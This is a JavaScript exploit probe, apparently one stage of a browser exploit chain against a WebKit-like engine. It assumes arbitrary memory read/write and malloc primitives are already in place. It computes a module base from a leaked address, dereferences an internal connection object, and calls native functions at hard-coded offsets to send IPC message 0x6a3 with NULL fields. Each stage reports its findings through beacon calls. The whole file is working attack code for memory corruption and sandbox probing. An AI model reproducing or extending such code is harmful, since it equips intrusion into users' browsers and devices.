// probe513 — native bridge 0x6a3 with a NULL String and NULL UserData.
// No fabricated StringImpl, no writes to module-malloc memory.
// Sender 0x8829c0: 0x710dc0(enc,0x6a3,0); 0x708330(enc,&String); 0x71ad10(&UD,enc);
// 0x70b210(conn,&enc,0,0).
const MSG = 0x6a3;
let S = 0, enc = 0, str = 0, ud = 0;
let base = 0n, WP = 0n, conn = 0n;
function u64at(a) { try { return BigInt.asUintN(64, read64(Number(a))); } catch (e) { return 0n; } }
function poc_prepare() {
  try {
    const t = native_context.targets;
    base = BigInt.asUintN(64, BigInt(t.ap)) - 0x3145ab0n;
    WP = u64at(base + 0x336e268n); conn = u64at(WP + 0x20n);
  } catch (e) { beacon('P513ERR', String(e)); }
  enc = malloc(0x240);           // ctor initializes the header
  str = malloc(8); write64(str, 0n);   // WTF::String null
  ud = malloc(8); write64(ud, 0n);     // UserData null
  S = malloc(8); write64(S, BigInt(enc));
  globalThis.POC_ROUNDS = 3;
  globalThis.PROBE_OUTPUTS = [];
  beacon('P513R', `base=0x${base.toString(16)}|conn=0x${conn.toString(16)}|enc=0x${enc.toString(16)}`);
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) {
    if (conn < 0x1000n) { beacon('P513NO', `conn=0x${conn.toString(16)}`); return [ER]; }
    return [
      { address: Number(base) + 0x710dc0, args: [enc, MSG, 0, 0, 0, 0], tag: 'ctor' },
      { address: Number(base) + 0x708330, args: [enc, str, 0, 0, 0, 0], tag: 'str' },
      { address: Number(base) + 0x71ad10, args: [ud, enc, 0, 0, 0, 0], tag: 'ud' },
      ER];
  }
  if (R === 1) return [{ address: Number(base) + 0x70b210, args: [Number(conn), S, 0, 0, 0, 0], tag: 'send' }, ER];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { beacon('P513A', `ctor=${n(v[1])}|str=${n(v[2])}|ud=${n(v[3])}`); return false; }
  if (R === 1) { beacon('P513B', `send=${n(v[1])}`); return false; }
  if (R === 2) { let a = -1n; try { a = u64at(S); } catch (e) {} beacon('P513', `Sstar=0x${a.toString(16)}`); return false; }
  return false;
}
function poc_finish() {}
